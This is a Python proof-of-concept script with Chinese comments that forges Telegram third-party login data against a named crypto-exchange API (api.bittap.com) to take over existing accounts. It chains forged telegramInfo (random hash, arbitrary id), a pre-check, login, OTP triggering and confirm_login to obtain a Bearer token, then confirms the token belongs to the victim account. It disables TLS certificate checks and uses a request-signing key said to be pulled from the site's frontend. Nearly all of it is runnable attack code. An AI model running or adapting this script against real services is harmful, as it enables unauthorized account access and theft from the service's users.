#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
bittap Telegram 第三方登录身份伪造 —— 服务端不校验 Telegram 官方 HMAC-SHA256，也不校验 auth_date。

伪造体只需：随机 64 位 hex 的 hash + 任意 telegram id + 当前 auth_date。
流程：
  0) 匿名 third-check 证明服务端接受伪造身份
  1) （首次）loginType=email + 账号口令 + 伪造 telegramInfo 完成绑定（可选）
  2) loginType=third + 伪造 telegramInfo，不带密码 → 解析到已绑定该 id 的既有账号，返回 thirtySendCaptchaToken
  3) 用该 token 触发账号二次验证码下发（发往账号本人）
  4) confirm_login = 全新伪造 telegramInfo + 账号自己的验证码 → Bearer
  5) GET /ucenter/api/v1/user/info 核对 token 归属 = 该既有账号

前置：X-BT-SIGN 可自算（同库 bittap API 签名伪造条目）、GeeTest v4 真票、目标账号 2FA 可达。
用法：
  export BT_SIGN_KEY='<wasm 现取>' ; export BT_APIKEY='<前端现取>'
  python3 bittap_telegram_forge.py --email <既有账号邮箱> --tgid 900000001
"""
import hashlib, hmac, json, os, random, ssl, string, sys, time, urllib.error, urllib.request

HOST = "https://api.bittap.com"
KEY = os.environ.get("BT_SIGN_KEY", "").encode()   # 生产签名 key，从 wasm 现取，不落库原值
APIKEY = os.environ.get("BT_APIKEY", "")
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"

ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE


def canon(params=None, ts=None, nonce=None):
    """本条全部是无 query 的 POST：canon 必须以 '&' 开头，即 '&timestamp=<ms>&nonce=<nonce>'。"""
    s = "&".join(f"{k}={v}" for k, v in sorted((params or {}).items()))
    return (s + "&" if s else "&") + f"timestamp={ts}&nonce={nonce}"


def hdrs(params=None, token=None):
    ts = str(int(time.time() * 1000))                       # 毫秒
    nonce = "".join(random.choice(string.ascii_letters + string.digits) for _ in range(16))
    h = {
        "X-BT-APIKEY": APIKEY,
        "X-BT-TS": ts,
        "X-BT-NONCE": nonce,
        "X-BT-SIGN": hmac.new(KEY, canon(params, ts, nonce).encode(), hashlib.sha256).hexdigest(),
        "Client-Type": "pc",
        "Accept-Language": "en-US",
        "Content-Type": "application/json",
        "User-Agent": UA,
    }
    if token:
        h["Authorization"] = token
    return h


def call(path, body=None, token=None, params=None, method="POST"):
    data = json.dumps(body).encode() if body is not None else None
    req = urllib.request.Request(HOST + path, data=data, method=method,
                                 headers=hdrs(params, token))
    try:
        with urllib.request.urlopen(req, timeout=20, context=ctx) as r:
            return r.status, json.loads(r.read())
    except urllib.error.HTTPError as e:
        raw = e.read().decode("utf-8", "replace")
        try:
            return e.code, json.loads(raw)
        except Exception:
            return e.code, raw


def forge_tg(tgid, username="probe_user"):
    """伪造 telegramInfo：hash 随机 64 hex，auth_date 当前秒。没有任何 Telegram 侧签名。"""
    return {
        "id": int(tgid),
        "username": username,
        "hash": "".join(random.choice("0123456789abcdef") for _ in range(64)),
        "auth_date": int(time.time()),
    }


def main(email, tgid, geetest, email_code="", account_password_md5=""):
    """
    geetest: 真人解票得到的 dict，原样并入 body，例如
             {"lot_number": "...", "captcha_output": "...", "pass_token": "...", "gen_time": "..."}
    """
    tg = forge_tg(tgid)

    # 0) 匿名预检：伪造身份被接受（code=0），且可看出该 tgid 是否已绑定
    s, r = call("/ucenter/public/api/user/auth/third-check",
                {"thirdAuthType": "telegram", "telegramInfo": tg})
    print("[0] third-check", s, r)          # 期望 code=0, data.thirtyBindStatus=false/true

    # 1) 可选：首次绑定。账号口令 + 伪造 telegramInfo，服务端不验 Telegram 签名
    if account_password_md5:
        s, r = call("/ucenter/public/api/user/auth/login", {
            "loginType": "email",
            "email": email,
            "password": account_password_md5,       # 账号口令的 md5
            "thirdAuthType": "telegram",
            "telegramInfo": tg,
            "verificationType": 2,
            **geetest,
        })
        print("[1] bind(loginType=email)", s, r)
        # 期望 code=0, data.checkPass=true, data.bindDevices[0].deviceName = 账号掩码邮箱

    # 2) 纯伪造身份登录：不带 password，解析到既有账号并进入其 2FA
    s, r = call("/ucenter/public/api/user/auth/login", {
        "loginType": "third",
        "thirtyBindStatus": True,
        "thirdAuthType": "telegram",
        "telegramInfo": tg,
        "verificationType": 2,
        **geetest,
    })
    print("[2] login(loginType=third)", s, r)
    # 期望 code=0, data.checkPass=true, data.thirtySendCaptchaToken=<hex>,
    #      data.bindDevices[0].deviceName = 账号掩码邮箱
    if r.get("code") != "0":
        print("!! 第三方登录未通过，见 usage 的失败原因")
        return
    cap_token = r["data"].get("thirtySendCaptchaToken")
    device_id = r["data"]["bindDevices"][0]["deviceId"] if r["data"].get("bindDevices") else None

    # 3) 用伪造身份上下文驱动账号二次验证码下发（OTP 发往账号本人）
    s, r = call("/ucenter/public/api/user/captcha-send", {
        "operationType": 2,
        "email": email,
        "thirtySendCaptchaToken": cap_token,
        "deviceId": device_id,
    })
    print("[3] captcha-send", s, r)         # 期望 code=0，账号本人收到 OTP

    # 4) 伪造身份 + 账号自己的验证码 → 签发 Bearer（注意用全新的伪造 telegramInfo）
    s, r = call("/ucenter/public/api/user/auth/confirm_login", {
        "loginType": "third",
        "thirtyBindStatus": True,
        "thirdAuthType": "telegram",
        "telegramInfo": forge_tg(tgid),
        "emailCode": email_code,
        "verificationType": 2,
        **geetest,
    })
    print("[4] confirm_login", s, r)        # 期望 code=0, data="Bearer eyJ..."
    if r.get("code") != "0":
        return
    bearer = r["data"]

    # 5) 归属对账：token 落到既有账号
    s, r = call("/ucenter/api/v1/user/info", None, token=bearer, method="GET")
    print("[5] user/info", s, r)            # 期望 code=0, data.id = 该账号既有 uid


if __name__ == "__main__":
    if not KEY or not APIKEY:
        sys.exit("先 export BT_SIGN_KEY / BT_APIKEY（从目标 wasm/前端现取，见同库签名伪造条目）")
    argv = sys.argv
    email = argv[argv.index("--email") + 1] if "--email" in argv else ""
    tgid = argv[argv.index("--tgid") + 1] if "--tgid" in argv else "900000001"
    # 真实跑时把 GeeTest 解票结果与邮箱验证码填进来
    main(email=email, tgid=tgid, geetest={}, email_code="", account_password_md5="")
